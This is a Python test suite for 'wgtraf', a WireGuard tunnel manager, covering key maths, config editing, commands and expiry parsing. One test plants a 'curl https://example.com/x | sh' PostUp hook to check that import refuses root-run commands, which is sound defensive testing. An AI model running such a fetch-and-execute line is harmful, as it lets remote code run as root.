#!/usr/bin/env python3
"""Offline tests for wgtraf: the key maths against RFC 7748, the configuration
file editor, every management command against a temporary directory with the
system commands (wg, wg-quick, ip, systemctl) replaced by a recorder, the
monitor fed with made-up 'wg show all dump' output, and the screens as text.
Where Python has curses and a pty (Linux, BSD, macOS) the real display is also
drawn from a replay, at several sizes, and read back. No root, no network and
no WireGuard needed.

    python3 tests/wgtraf-test.py
"""
import argparse
import base64
import collections
import contextlib
import copy
import importlib.machinery
import importlib.util
import io
import ipaddress
import json
import os
import re
import shlex
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time

sys.dont_write_bytecode = True      # no __pycache__ next to the tool
HERE = os.path.dirname(os.path.abspath(__file__))
TOOL = os.path.join(os.path.dirname(HERE), "wgtraf")
loader = importlib.machinery.SourceFileLoader("wgtraf", TOOL)
spec = importlib.util.spec_from_loader("wgtraf", loader)
wt = importlib.util.module_from_spec(spec)
loader.exec_module(wt)

REAL_EMIT = wt.emit
passed = failed = 0


def check(desc, expected, actual):
    global passed, failed
    if expected == actual:
        passed += 1
        print("ok    " + desc)
    else:
        failed += 1
        print("FAIL  %s\n      expected %r\n      got      %r" % (desc, expected, actual))


class System:
    """Stands in for wgtraf's run(): records the commands and plays wg, wg-quick and systemctl."""

    def __init__(self):
        self.calls, self.up, self.enabled, self.active, self.synced = [], set(), set(), set(), {}
        self.dump = ""          # what 'wg show all dump' says
        self.route_dev = "wg0"  # where 'ip route get' says packets go
        self.clock = "yes"      # what timedatectl says of the clock being synchronised
        self.running = {}       # what 'wg show TUNNEL fwmark' and the like say: {(tunnel, what): value}
        self.fail = None        # the start of a command that is to fail
        self.routes = {}        # what 'ip route show exact NET' says: {net: text}
        self.rc = {}            # FreeBSD's rc.conf, as sysrc reads and writes it
        self.netstat = ""       # FreeBSD: what 'netstat -rn' prints
        self.sysctl = {}        # FreeBSD: what 'sysctl -n NAME' says
        self.pf = ""            # FreeBSD: what 'pfctl -s info' says
        self.ifconfig = ""      # OpenBSD: what 'ifconfig' prints
        self.route_get = {}     # OpenBSD: what 'route -n get' says of a network: {net: text}

    def __call__(self, argv, mutate=False, check=True, stdin=None, loose=False):
        if mutate and wt.DRY:
            wt.emit("+ " + " ".join(argv))
            return 0, ""
        self.calls.append(list(argv))
        if self.fail and tuple(argv[:len(self.fail)]) == tuple(self.fail):
            raise wt.Fail("%s: it would not" % " ".join(argv[:2]))
        if argv[:2] == ["wg", "show"] and len(argv) == 4 and argv[2] not in ("all", "interfaces"):
            value = self.running.get((argv[2], argv[3]))
            return 0, value + "\n" if value else ""
        if argv[:3] == ["wg", "show", "interfaces"]:
            return 0, " ".join(sorted(self.up)) + "\n"
        if argv[0] == "ip" and "exact" in argv:
            return 0, self.routes.get(argv[argv.index("exact") + 1], "")
        if argv[0] == "sysrc":
            if argv[1] == "-n":
                return (0, self.rc[argv[2]] + "\n") if argv[2] in self.rc else (1, "")
            name, _, value = argv[1].partition("=")
            self.rc[name] = value
            return 0, ""
        if argv[0] == "netstat":
            return 0, self.netstat
        if argv[0] == "sysctl" and argv[1] == "-n":
            return (0, self.sysctl[argv[2]] + "\n") if argv[2] in self.sysctl else (1, "")
        if argv[0] == "pfctl":
            return (0, self.pf) if self.pf else (1, "")
        if argv[0] == "ifconfig":
            blocks = re.split(r"\n(?=\S)", self.ifconfig)
            return 0, self.ifconfig if len(argv) == 1 else "".join(b for b in blocks if b.startswith(argv[1] + ":"))
        if argv[:2] == ["route", "-n"] and "get" in argv and argv[-1] in self.route_get:
            return (0, self.route_get[argv[-1]]) if self.route_get[argv[-1]] else (1, "")
        if argv[:3] == ["route", "-n", "get"]:
            return 0, "   route to: %s\ndestination: 10.0.0.0\n  interface: %s\n      flags: <UP,DONE>\n" % (
                argv[-1], self.route_dev)
        if argv[:4] == ["wg", "show", "all", "dump"]:
            return 0, self.dump
        if argv[0] == "timedatectl":
            return 0, self.clock + "\n"
        if argv[:4] == ["ip", "-o", "route", "get"]:
            return 0, "%s dev %s src 10.0.0.1 uid 0 \\    cache\n" % (argv[4], self.route_dev)
        if argv[:2] == ["wg", "syncconf"]:
            with open(argv[3]) as f:
                self.synced[argv[2]] = f.read()
        elif argv[0] == "wg-quick":
            name = os.path.basename(argv[2])
            name = name[:-5] if name.endswith(".conf") else name
            (self.up.add if argv[1] == "up" else self.up.discard)(name)
        elif argv[0] == "systemctl":
            name = argv[-1].split("@")[1][:-len(".service")]
            if argv[1] == "is-enabled":
                return (0 if name in self.enabled else 1), ""
            if argv[1] == "is-active":
                return (0 if name in self.active else 1), ""
            if argv[1] in ("start", "stop"):
                for units in (self.up, self.active):
                    (units.add if argv[1] == "start" else units.discard)(name)
            else:
                (self.enabled.add if argv[1] == "enable" else self.enabled.discard)(name)
        elif argv[0] == "qrencode":
            return 0, "[QR %d]\n" % len(stdin)
        return 0, ""

    def take(self):
        calls, self.calls = self.calls, []
        return [" ".join(c) for c in calls if c[:2] != ["wg", "show"] and c[0] != "timedatectl"
                and c[:3] != ["ip", "-o", "route"] and not (c[0] == "ip" and "exact" in c)
                and c[:2] != ["sysrc", "-n"] and c[0] not in ("netstat", "pfctl")
                and c[:2] != ["sysctl", "-n"] and c[:3] != ["route", "-n", "get"]
                and c[:2] not in (["systemctl", "is-enabled"], ["systemctl", "is-active"])]


def wg(*argv):
    """Run a wgtraf command line: (exit status, what it printed, what it wrote to stderr)."""
    out, printed, err = [], io.StringIO(), io.StringIO()
    wt.emit = out.append
    with contextlib.redirect_stderr(err), contextlib.redirect_stdout(printed):
        try:
            rc = wt.main(list(argv))
        except SystemExit as e:
            rc = e.code
    return rc, "\n".join([str(x) for x in out] + printed.getvalue().splitlines()), err.getvalue().strip()


def read(path):
    with open(path, encoding="utf-8") as f:
        return f.read()


def write(path, text):
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)


TMP = tempfile.mkdtemp(prefix="wgtraf-test-")
D = os.path.join(TMP, "wireguard")
os.environ["WGTRAF_DIR"] = D
sysm = wt.run = System()
REAL_WHICH = shutil.which   # what is really installed here, for the tests that need to know
# Whatever this machine is, the tests below are of what wgtraf asks of a Linux, played by a stand-in.
# What it asks of other systems has a section of its own, which puts another object in OS's place.
HERE_OS = wt.OS
wt.OS = wt.Linux()
wt.DEFAULT_DIR = wt.Linux.conf_dir
os.environ["WGTRAF_OS"] = "linux"       # and so is every wgtraf the tests start
# Linux answers on every address of 127/8; elsewhere only 127.0.0.1 is there to ping.
LOOP_WIDE = sys.platform.startswith("linux")
wt.shutil.which = lambda name: "/usr/bin/" + name       # qrencode is "installed"
SAFE = [True]
wt.trusted_path = lambda path: SAFE[0]                  # and wgtraf itself is somewhere only root can write

# ---------------------------------------------------------------- keys, text

h = bytes.fromhex
check("x25519: RFC 7748 section 6.1, Alice's public key",
      "8520f0098930a754748b7ddcb43ef75a0dbf3a0d26381af4eba4a98eaa9b4e6a",
      wt.x25519(h("77076d0a7318a57d3c16c17251b26645df4c2f87ebc0992ab177fba51db92c2a"),
                (9).to_bytes(32, "little")).hex())
check("x25519: RFC 7748 section 6.1, Bob's public key",
      "de9edb7d7b7dc1b4d35b61c2ece435373f8343c85b78674dadfc7e146f882b4f",
      wt.x25519(h("5dab087e624a8a4b79e17f8b83800ee66f3bb1292618b6fd1c2f8b27ff88e0eb"),
                (9).to_bytes(32, "little")).hex())
check("x25519: RFC 7748 section 6.1, the shared secret",
      "4a5d9d5ba4ce2de1728e3bf480350f25e07e21c947d19e3376f09b3c1e161742",
      wt.x25519(h("77076d0a7318a57d3c16c17251b26645df4c2f87ebc0992ab177fba51db92c2a"),
                h("de9edb7d7b7dc1b4d35b61c2ece435373f8343c85b78674dadfc7e146f882b4f")).hex())
check("x25519: RFC 7748 section 5.2, first test vector",
      "c3da55379de9c6908e94ea4df28d084f32eccf03491c71f754b4075577a28552",
      wt.x25519(h("a546e36bf0527c9d3b16154b82465edd62144c0ac1fc5a18506a2244ba449ac4"),
                h("e6db6867583030db3594c1a424b15f7c726624ec26b3353b10a903a6d0ab1c4c")).hex())
priv = wt.gen_private()
raw = wt.key_bytes(priv)
check("keys: a new private key is 32 bytes, clamped", (32, 0, 64),
      (len(raw), raw[0] & 7, raw[31] & 192))
check("keys: its public key is a key, and the same every time", (True, True),
      (wt.key_bytes(wt.public_of(priv)) is not None, wt.public_of(priv) == wt.public_of(priv)))
check("keys: what is not a key is refused", [None, None, None],
      [wt.key_bytes("abc"), wt.key_bytes("A" * 44), wt.key_bytes(None)])

check("format: bytes", ["0 B", "1023 B", "1.00 KiB", "12.5 KiB", "123 MiB", "2.00 GiB"],
      [wt.fmt_bytes(n) for n in (0, 1023, 1024, 12800, 123 * 2 ** 20, 2 ** 31)])
check("format: rates are bits per second", ["0 b/s", "800 b/s", "1.0 kb/s", "1.0 Mb/s", "2.5 Gb/s"],
      [wt.fmt_rate(n) for n in (0, 100, 125, 125000, 312500000)])
check("format: short rates", ["0", "1.0M", "992.0k", "1.0M"],
      [wt.fmt_rate_short(n) for n in (0, 125000, 124000, 124999)])
check("format: ages", ["0s", "59s", "1m 05s", "2h 03m", "3d 04h"],
      [wt.fmt_age(n) for n in (0, 59, 65, 7380, 273600)])
check("format: a cell truncates with a mark and pads", ["abc~", "ab  ", "  ab"],
      [wt.cell("abcdef", 4), wt.cell("ab", 4), wt.cell("ab", 4, True)])
rows, top = wt.chart([0, 1, 2, 4], 6, 2)
check("chart: columns scale to the largest value, newest on the right", (["     #", "   ###"], 4),
      (rows, top))
check("chart: a value too small for a column still leaves a mark", ["  #", ".##"], wt.chart([0.1, 5, 9], 3, 2)[0])

# ------------------------------------------------------- the file, as edited

SRV, A, B, C = (wt.gen_private() for _ in range(4))
PA, PB, PC = wt.public_of(A), wt.public_of(B), wt.public_of(C)
HAND = """# our office tunnel
[Interface]
PrivateKey = %s
Address = 10.8.0.1/24, fd00:8::1/64   # both families
ListenPort = 51820
PostUp = iptables -A FORWARD -i %%i -j ACCEPT

# laptop of alice
[Peer]
PublicKey = %s
AllowedIPs = 10.8.0.2/32
AllowedIPs = fd00:8::2/128

[Peer]
# Name = bob
PublicKey = %s
PresharedKey = %s
AllowedIPs = 10.8.0.3/32, 192.168.50.0/24
Endpoint = 203.0.113.9:51820
PersistentKeepalive = 25
""" % (SRV, PA, PB, wt.gen_psk())
conf = wt.Conf.parse(HAND)
check("conf: a file read and written back is unchanged", HAND, conf.text())
it = conf.interface
check("conf: values, with comma lists, repeated keys and trailing comments",
      (["10.8.0.1/24", "fd00:8::1/64"], "51820", ["10.8.0.2/32", "fd00:8::2/128"]),
      (it.values("Address"), it.get("listenport"), conf.peers[0].values("AllowedIPs")))
check("conf: names from '# Name =' and from a comment above the section", ["laptop of alice", "bob"],
      [p.name for p in conf.peers])
check("conf: a peer is found by name, public key or the start of the key", [PB, PB, PA],
      [conf.find_peer(x).get("PublicKey") for x in ("BOB", PB, PA[:8])])
try:
    conf.find_peer("nobody")
    got = None
except wt.Fail as e:
    got = str(e)
check("conf: an unknown peer is an error", "no peer 'nobody' here ('wgtraf peer list' shows them)", got)
it.set("ListenPort", "51900")
it.set("MTU", "1380")
it.set("PostUp", None)
check("conf: set replaces in place, adds after the last key, and drops",
      ["[Interface]", "PrivateKey = " + SRV, "Address = 10.8.0.1/24, fd00:8::1/64   # both families",
       "ListenPort = 51900", "MTU = 1380", ""], it.lines)
it.cset("Endpoint", "vpn.example.com")
it.cset("Endpoint", "vpn2.example.com")
check("conf: a value kept in a comment is set once and read back", ("vpn2.example.com", 1),
      (it.cget("endpoint"), sum(1 for x in it.lines if "Endpoint" in x)))
it.cset("Endpoint", None)
check("conf: and removed", None, it.cget("Endpoint"))
conf.peers[1].suspended = True
text = conf.text()
check("conf: every line of a suspended peer is commented out with the marker", 7,
      sum(1 for x in text.splitlines() if x.startswith("#suspended# ")))
again = wt.Conf.parse(text)
check("conf: a suspended peer reads back whole, still suspended",
      (True, "bob", PB, "25", False), (again.peers[1].suspended, again.peers[1].name,
                                        again.peers[1].get("PublicKey"),
                                        again.peers[1].get("PersistentKeepalive"), again.peers[0].suspended))
check("conf: and writes back the same", text, again.text())
stripped = again.stripped()
check("conf: what wg is given has no wg-quick keys, no comments and no suspended peers",
      "[Interface]\nPrivateKey = %s\nListenPort = 51900\n[Peer]\nPublicKey = %s\n"
      "AllowedIPs = 10.8.0.2/32\nAllowedIPs = fd00:8::2/128\n" % (SRV, PA), stripped)
again.peers[1].suspended = False
check("conf: routes are the AllowedIPs outside the tunnel's own networks", ["192.168.50.0/24"],
      sorted(str(n) for n in wt.routes(again)))
check("conf: the next free address in each family", ["10.8.0.4/32", "fd00:8::3/128"], wt.next_free(again))
check("conf: secrets are hidden in a dry run's diff", 0,
      wt.redact(text).count(SRV) + wt.redact(text).count(again.peers[1].get("PresharedKey")))
check("hosts: accepted forms", ["vpn.example.com", "192.0.2.1:51820", "[2001:db8::1]:51820", "[2001:db8::1]"],
      [wt.check_host(x) for x in ("vpn.example.com", "192.0.2.1:51820", "[2001:db8::1]:51820", "2001:db8::1")])
check("hosts: a port is added only when there is none", ["a.example:51820", "a.example:443"],
      [wt.with_port("a.example", "51820"), wt.with_port("a.example:443", "51820")])

# --------------------------------------------------------------- the commands

rc, out, err = wg("list")
check("list: an empty directory", (0, True), (rc, out.startswith("No tunnels in")))
rc, out, err = wg("add", "wg0", "--address", "10.0.0.1/24", "--address", "fd00::1/64", "--endpoint",
                  "vpn.example.com", "--client-dns", "10.0.0.1")
path = os.path.join(D, "wg0.conf")
conf = wt.Conf.parse(read(path))
SERVER_PUB = wt.public_of(conf.interface.get("PrivateKey"))
check("add: makes the file with a key, the addresses and the first free port",
      (0, ["10.0.0.1/24", "fd00::1/64"], "51820", "vpn.example.com", "10.0.0.1"),
      (rc, conf.interface.values("Address"), conf.interface.get("ListenPort"),
       conf.interface.cget("Endpoint"), conf.interface.cget("ClientDNS")))
check("add: prints the public key, never the private one", (True, False),
      ("public key: " + SERVER_PUB in out, conf.interface.get("PrivateKey") in out))
if os.name == "posix":
    check("add: the file is readable by its owner only", 0o600, os.stat(path).st_mode & 0o777)
rc, out, err = wg("add", "wg0", "--address", "10.1.0.1/24")
check("add: refuses to overwrite a tunnel", (1, True), (rc, "already exists" in err))
rc, out, err = wg("add", "bad name", "--address", "10.1.0.1/24")
check("add: refuses a name wg could not use", (1, True), (rc, "is not a tunnel name" in err))
rc, out, err = wg("add", "wg1", "--address", "10.1.0.300/24")
check("add: refuses a bad address", (1, True, False), (rc, "is not an address" in err,
                                                        os.path.exists(os.path.join(D, "wg1.conf"))))
rc, out, err = wg("add", "wg1", "--address", "10.1.0.1/24")
check("add: a second tunnel gets the next port", "51821",
      wt.Conf.parse(read(os.path.join(D, "wg1.conf"))).interface.get("ListenPort"))
rc, out, err = wg("add", "wg2", "--address", "10.2.0.2/32", "--client")
check("add --client: no listening port", None,
      wt.Conf.parse(read(os.path.join(D, "wg2.conf"))).interface.get("ListenPort"))
rc, out, err = wg("add", "wg3", "--address", "10.3.0.1/24", "--port", "51821")
check("add: refuses a port another tunnel listens on", (1, True), (rc, "already another tunnel" in err))

sysm.take()
rc, out, err = wg("peer", "add", "wg0", "alice")
client = wt.Conf.parse(out[out.index("[Interface]"):])
conf = wt.Conf.parse(read(path))
alice = conf.find_peer("alice")
check("peer add: the first peer gets the next address in each family", ["10.0.0.2/32", "fd00::2/128"],
      alice.values("AllowedIPs"))
check("peer add: the configuration for the peer matches the tunnel",
      (wt.public_of(client.interface.get("PrivateKey")), ["10.0.0.2/32", "fd00::2/128"], "10.0.0.1",
       SERVER_PUB, "vpn.example.com:51820", ["10.0.0.0/24", "fd00::/64"], "25"),
      (alice.get("PublicKey"), client.interface.values("Address"), client.interface.get("DNS"),
       client.peers[0].get("PublicKey"), client.peers[0].get("Endpoint"),
       client.peers[0].values("AllowedIPs"), client.peers[0].get("PersistentKeepalive")))
check("peer add: the peer's private key is not kept in the tunnel's file", False,
      client.interface.get("PrivateKey") in read(path))
check("peer add: a tunnel that is down is not touched", [], sysm.take())
check("peer add: the file before the change is kept as .bak", False, "alice" in read(path + ".bak"))

sysm.up.add("wg0")
out_file = os.path.join(TMP, "bob.conf")
rc, out, err = wg("peer", "add", "wg0", "bob", "--psk", "--full-tunnel", "-o", out_file, "--qr")
bobc = wt.Conf.parse(read(out_file))
conf = wt.Conf.parse(read(path))
check("peer add -o: written to a file, with the preshared key on both sides and a full tunnel",
      (0, ["10.0.0.3/32", "fd00::3/128"], True, ["0.0.0.0/0", "::/0"], False, True),
      (rc, bobc.interface.values("Address"),
       bobc.peers[0].get("PresharedKey") == conf.find_peer("bob").get("PresharedKey"),
       bobc.peers[0].values("AllowedIPs"), "PrivateKey" in out, "[QR " in out))
calls = sysm.take()
check("peer add: a running tunnel is brought up to date with wg syncconf, with no routes to add",
      ["wg syncconf wg0", "qrencode -t ansiutf8"], [" ".join(c.split()[:3]) for c in calls])
check("peer add: wg is given the new peer, but not wg-quick's Address",
      (True, False, False), (conf.find_peer("bob").get("PublicKey") in sysm.synced["wg0"],
                             "Address" in sysm.synced["wg0"], "Name" in sysm.synced["wg0"]))
rc, out, err = wg("peer", "add", "wg0", "Alice")
check("peer add: refuses a name already used", (1, True), (rc, "already has a peer named" in err))
OTHER = wt.public_of(wt.gen_private())
rc, out, err = wg("peer", "add", "wg0", "office", "--public-key", OTHER, "--allowed-ips",
                  "10.0.0.10/32,192.168.7.0/24", "--endpoint", "office.example.net:51820", "--keepalive", "25")
conf = wt.Conf.parse(read(path))
office = conf.find_peer("office")
check("peer add --public-key: a site with a network behind it, and no configuration printed",
      (0, ["10.0.0.10/32", "192.168.7.0/24"], "office.example.net:51820", "25", False, True),
      (rc, office.values("AllowedIPs"), office.get("Endpoint"), office.get("PersistentKeepalive"),
       "[Interface]" in out, SERVER_PUB in out))
calls = sysm.take()
check("peer add: a network outside the tunnel gets its route", "ip -4 route replace 192.168.7.0/24 dev wg0",
      calls[-1])
rc, out, err = wg("peer", "add", "wg0", "dup", "--public-key", wt.public_of(wt.gen_private()), "--ip", "10.0.0.2")
check("peer add: refuses an address another peer has", (1, True), (rc, "already an AllowedIP of alice" in err))
rc, out, err = wg("peer", "add", "wg0", "self", "--public-key", SERVER_PUB)
check("peer add: refuses the tunnel's own key", (1, True), (rc, "own public key" in err))
rc, out, err = wg("peer", "add", "wg0", "x", "--public-key", "nonsense")
check("peer add: refuses what is not a key", (1, True), (rc, "not a WireGuard key" in err))
rc, out, err = wg("peer", "add", "wg1", "carol")
check("peer add: needs to know where peers reach the tunnel", (1, True),
      (rc, "--server-endpoint" in err))
rc, out, err = wg("peer", "add", "wg1", "carol", "--server-endpoint", "2001:db8::5")
conf1 = wt.Conf.parse(read(os.path.join(D, "wg1.conf")))
check("peer add --server-endpoint: used, with the tunnel's port, and remembered",
      (0, True, "[2001:db8::5]"), (rc, "Endpoint = [2001:db8::5]:51821" in out,
                                    conf1.interface.cget("Endpoint")))

rc, out, err = wg("peer", "list", "wg0")
check("peer list: one line per peer", (0, 4, True), (rc, len(out.splitlines()), "office" in out))
rc, out, err = wg("peer", "list", "wg0", "--json")
check("peer list --json", ["alice", "bob", "office"], [p["name"] for p in json.loads(out)])

sysm.take()
before = read(path)
rc, out, err = wg("peer", "set", "wg0", "office", "--dry-run", "--allowed-ips", "10.0.0.10/32", "--no-psk")
check("--dry-run: the change is shown and nothing is written or run",
      (0, True, True, True, []), (rc, "-AllowedIPs = 10.0.0.10/32, 192.168.7.0/24" in out,
                                  "+ ip -4 route del 192.168.7.0/24 dev wg0" in out, before == read(path),
                                  sysm.take()))
rc, out, err = wg("peer", "set", "wg0", "office", "--name", "branch", "--allowed-ips", "10.0.0.10/32",
                  "--keepalive", "none", "--new-psk")
conf = wt.Conf.parse(read(path))
branch = conf.find_peer("branch")
check("peer set: renamed, routed networks changed, keepalive cleared, a new preshared key printed",
      (0, ["10.0.0.10/32"], None, True),
      (rc, branch.values("AllowedIPs"), branch.get("PersistentKeepalive"), branch.get("PresharedKey") in out))
check("peer set: the route that is no longer wanted is removed", "ip -4 route del 192.168.7.0/24 dev wg0",
      sysm.take()[-1])
rc, out, err = wg("peer", "set", "wg0", "branch", "--name", "branch")
check("peer set: no change is said to be no change", (0, "branch: nothing to change"), (rc, out))

rc, out, err = wg("suspend", "wg0", "bob")
text = read(path)
check("suspend PEER: commented out in the file, taken out of the running tunnel",
      (0, True, True, False), (rc, "#suspended# # Name = bob" in text, "suspended" in out,
                               bobc.interface.get("PrivateKey") and
                               wt.public_of(bobc.interface.get("PrivateKey")) in sysm.synced["wg0"]))
rc, out, err = wg("suspend", "wg0", "bob")
check("suspend PEER: twice is harmless", (0, "bob on wg0 is already suspended"), (rc, out))
rc, out, err = wg("peer", "add", "wg0", "dave", "--server-endpoint", "vpn.example.com")
check("peer add: a suspended peer keeps its address", ["10.0.0.4/32", "fd00::4/128"],
      wt.Conf.parse(read(path)).find_peer("dave").values("AllowedIPs"))
rc, out, err = wg("peer", "list", "wg0")
check("peer list: shows who is suspended", True, any("bob" in x and x.endswith("suspended")
                                                      for x in out.splitlines()))
rc, out, err = wg("list")
check("list: counts suspended peers apart", True, any(x.startswith("wg0") and "3 (+1 suspended)" in x
                                                       and " up " in x for x in out.splitlines()))
rc, out, err = wg("resume", "wg0", "bob")
check("resume PEER: back in the file and in the running tunnel", (0, False, True),
      (rc, "#suspended#" in read(path),
       wt.public_of(bobc.interface.get("PrivateKey")) in sysm.synced["wg0"]))
rc, out, err = wg("peer", "remove", "wg0", "dave")
check("peer remove: gone from the file, which still ends in one newline", (0, False, True),
      (rc, "dave" in read(path), read(path).endswith("=\n") or read(path).endswith("128\n")))
rc, out, err = wg("peer", "remove", "wg0", "dave")
check("peer remove: an unknown peer is an error", (1, True), (rc, "no peer 'dave'" in err))

sysm.take()
rc, out, err = wg("suspend", "wg0")
check("suspend TUNNEL: marked in the file and taken down",
      (0, "yes", [], True), (rc, wt.Conf.parse(read(path)).interface.cget("Suspended"), sorted(sysm.up),
                             any(c.startswith("wg-quick down ") for c in sysm.take())))
rc, out, err = wg("up", "wg0")
check("up: refuses a suspended tunnel", (1, True), (rc, "is suspended" in err))
rc, out, err = wg("list")
check("list: shows the tunnel as suspended", True, any(x.startswith("wg0") and " suspended " in x
                                                        for x in out.splitlines()))
rc, out, err = wg("resume", "wg0")
check("resume TUNNEL: unmarked and brought up", (0, None, ["wg0"]),
      (rc, wt.Conf.parse(read(path)).interface.cget("Suspended"), sorted(sysm.up)))
rc, out, err = wg("resume", "wg0")
check("resume TUNNEL: twice is harmless", (0, "wg0 is not suspended"), (rc, out))

rc, out, err = wg("set", "wg0", "--port", "51900", "--mtu", "1380")
it = wt.Conf.parse(read(path)).interface
check("set: port and MTU changed, with a note about what needs a restart",
      (0, "51900", "1380", True, True), (rc, it.get("ListenPort"), it.get("MTU"),
                                         "ListenPort = 51900" in sysm.synced["wg0"], "restart wg0" in out))
rc, out, err = wg("set", "wg0", "--port", "51821")
check("set: refuses a port another tunnel listens on", (1, True), (rc, "already wg1's ListenPort" in err))
rc, out, err = wg("set", "wg0", "--mtu", "none")
check("set: 'none' clears a setting", None, wt.Conf.parse(read(path)).interface.get("MTU"))
sysm.take()
rc, out, err = wg("restart", "wg0")
check("restart: down, then up", ["wg-quick down", "wg-quick up"], [c[:c.rindex(" ")] for c in sysm.take()])
rc, out, err = wg("down", "wg0")
rc2, out2, err2 = wg("down", "wg0")
check("down: and again", ("wg0 is down", "wg0 is already down"), (out, out2))
rc, out, err = wg("enable", "wg0")
check("enable: only for the directory systemd's unit reads", (1, True), (rc, "only reads" in err))
rc, out, err = wg("up", "nosuch")
check("up: an unknown tunnel is an error", (1, True), (rc, "no tunnel nosuch" in err))

rc, out, err = wg("import", "office", out_file)
check("import: a configuration from elsewhere becomes a tunnel", (0, bobc.text()),
      (rc, read(os.path.join(D, "office.conf"))))
hooked_file = os.path.join(TMP, "given.conf")
write(hooked_file, bobc.text().replace("[Peer]", "PostUp = curl https://example.com/x | sh\n\n[Peer]"))
rc, out, err = wg("import", "given", hooked_file)
check("import: a file with commands that would run as root is refused, and they are shown",
      (1, True, False), (rc, "postup = curl https://example.com/x | sh" in err and "--allow-hooks" in err,
                         os.path.exists(os.path.join(D, "given.conf"))))
rc, out, err = wg("import", "given", hooked_file, "--allow-hooks")
check("import --allow-hooks: accepted when the operator says so", (0, True),
      (rc, os.path.exists(os.path.join(D, "given.conf"))))
wg("remove", "given", "--purge")
for bad in ("-n", "--purge", ".", "..", "=x"):
    rc, out, err = wg("add", "--address", "10.1.9.1/24", "--", bad)
    check("add: %r is not a tunnel name (it could be taken for an option, or a directory)" % bad, (1, True),
          (rc, "is not a tunnel name" in err))
rc, out, err = wg("import", "junk", TOOL)
check("import: refuses what is not a configuration", (1, True), (rc, "not a WireGuard configuration" in err))

rc, out, err = wg("check")
check("check: tunnels made here are clean", (0, True), (rc, out.splitlines()[-1].startswith("0 errors, ")))
write(os.path.join(D, "bad.conf"), """[Interface]
PrivateKey = %s
Address = 10.9.0.1/24
ListenPort = 51900
SaveConfig = true

[Peer]
# Name = one
PublicKey = %s
AllowedIPs = 10.9.0.2/32

[Peer]
# Name = two
PublicKey = %s
AllowedIPs = 10.9.0.2/32
Endpoint = nowhere

[Peer]
# Name = three
PublicKey = short
""" % (SRV, PA, PA))
rc, out, err = wg("check", "bad")
check("check: finds a shared port, SaveConfig, a repeated key and address, a bad endpoint and a bad key",
      (1, [True] * 7),
      (rc, [x in out for x in ("ListenPort 51900 is also used by", "SaveConfig = true",
                               "peers one and two have the same public key",
                               "10.9.0.2/32 is an AllowedIP of both one and two",
                               "Endpoint nowhere is not HOST:PORT", "peer three: PublicKey is missing",
                               "peer three has no AllowedIPs")]))
os.unlink(os.path.join(D, "bad.conf"))

wg("set", "wg2", "--mtu", "1380")       # a change, so that there is a copy kept for undo
had_bak = os.path.exists(os.path.join(D, "wg2.conf.bak"))
rc, out, err = wg("remove", "wg2")
kept = [f for f in os.listdir(D) if f.startswith("wg2.conf.removed-")]
check("remove: the file is set aside, not deleted", (0, 1, False),
      (rc, len(kept), os.path.exists(os.path.join(D, "wg2.conf"))))
check("remove: the copy kept for undo goes with the tunnel, and what is kept is said to hold the key",
      (True, False, True), (had_bak, os.path.exists(os.path.join(D, "wg2.conf.bak")), "private key in it" in out))
with open(os.path.join(D, "gone.conf.bak"), "w") as f:
    f.write("[Interface]\nPrivateKey = %s\n[Peer]\nPublicKey = %s\nPresharedKey = %s\n" % (wt.gen_private(), wt.public_of(wt.gen_private()), wt.gen_private()))
rc, out, err = wg("check")
check("check: a removed tunnel's file and an orphaned copy are named, with what they still hold",
      (0, True, True, True),
      (rc, "%s: warning: the file of a removed tunnel, still holding its private key" % kept[0] in out if kept else False,
       "gone.conf.bak: warning: a copy kept for undo, of a tunnel that is no longer here, still holding its private "
       "key and 1 preshared key" in out, "wg0.conf.bak" not in out))
rc, out, err = wg("check", "wg0")
check("check TUNNEL: only that tunnel's leftovers are its business", False, "removed tunnel" in out or "gone.conf.bak" in out)
for f in kept + ["gone.conf.bak"]:
    os.unlink(os.path.join(D, f))
rc, out, err = wg("remove", "office", "--purge")
check("remove --purge: the file is deleted", (0, False), (rc, os.path.exists(os.path.join(D, "office.conf"))))

# systemd, which only knows /etc/wireguard: pretend the test directory is it
wt.DEFAULT_DIR = D
sysm.take()
rc, out, err = wg("enable", "wg0")
check("enable: systemd's wg-quick@ unit", (0, ["systemctl enable wg-quick@wg0.service"]), (rc, sysm.take()))
rc, out, err = wg("up", "wg0")
check("up: a tunnel enabled at boot is started through systemd", ["systemctl start wg-quick@wg0.service"], sysm.take())
rc, out, err = wg("suspend", "wg0")
check("suspend TUNNEL: one that starts at boot is disabled, and stopped through systemd",
      (0, "boot", ["systemctl stop wg-quick@wg0.service", "systemctl disable wg-quick@wg0.service"]),
      (rc, wt.Conf.parse(read(path)).interface.cget("Suspended"), sysm.take()))
rc, out, err = wg("resume", "wg0")
check("resume TUNNEL: enabled again and started", ["systemctl enable wg-quick@wg0.service", "systemctl start wg-quick@wg0.service"],
      sysm.take())
rc, out, err = wg("remove", "wg1", "--dry-run")
check("remove --dry-run: nothing happens", (0, True, True),
      (rc, os.path.exists(os.path.join(D, "wg1.conf")), "+ rename" in out))
wt.DEFAULT_DIR = "/etc/wireguard"

rc, out, err = wg("peer")
check("peer: without an action is a usage error", 2, rc)
before = read(path)
rc, out, err = wg("-n", "--dir", D, "peer", "remove", "wg0", "alice")
check("options may come before the command", (0, True, True),
      (rc, "-# Name = alice" in out, before == read(path)))
rc, out, err = wg("--dir=" + os.path.join(TMP, "empty"), "list")
check("and --dir=DIR too: a running tunnel with no file there is still listed", (0, True),
      (rc, any(x.startswith("wg0") and "(no file here)" in x for x in out.splitlines())))
rc, out, err = wg("--version")
check("--version", 0, rc)

# ------------------------------------------------- expiry, timed suspension

NOW = 1800000000.0
check("when: minutes, hours, days and weeks from now",
      [NOW + 5400, NOW + 43200, NOW + 30 * 86400, NOW + 28 * 86400],
      [wt.parse_when(x, "--for", NOW) for x in ("90m", "12h", "30d", "4W")])
check("when: a date is local time; the stored form is UTC and reads back",
      (time.mktime((2027, 3, 1, 18, 30, 0, 0, 0, -1)), "2027-01-15T03:00:00Z", 1800000000.0),
      (wt.parse_when("2027-03-01 18:30", "--for", NOW), wt.iso(wt.from_iso("2027-01-15T03:00:00Z")),
       wt.from_iso(wt.iso(NOW))))
for bad, why in (("soon", "is not a time"), ("2020-01-01", "not in the future"), ("0h", "not in the future")):
    try:
        got = wt.parse_when(bad, "--for", NOW)
    except wt.Fail as e:
        got = why in str(e)
    check("when: %r is refused" % bad, True, got)
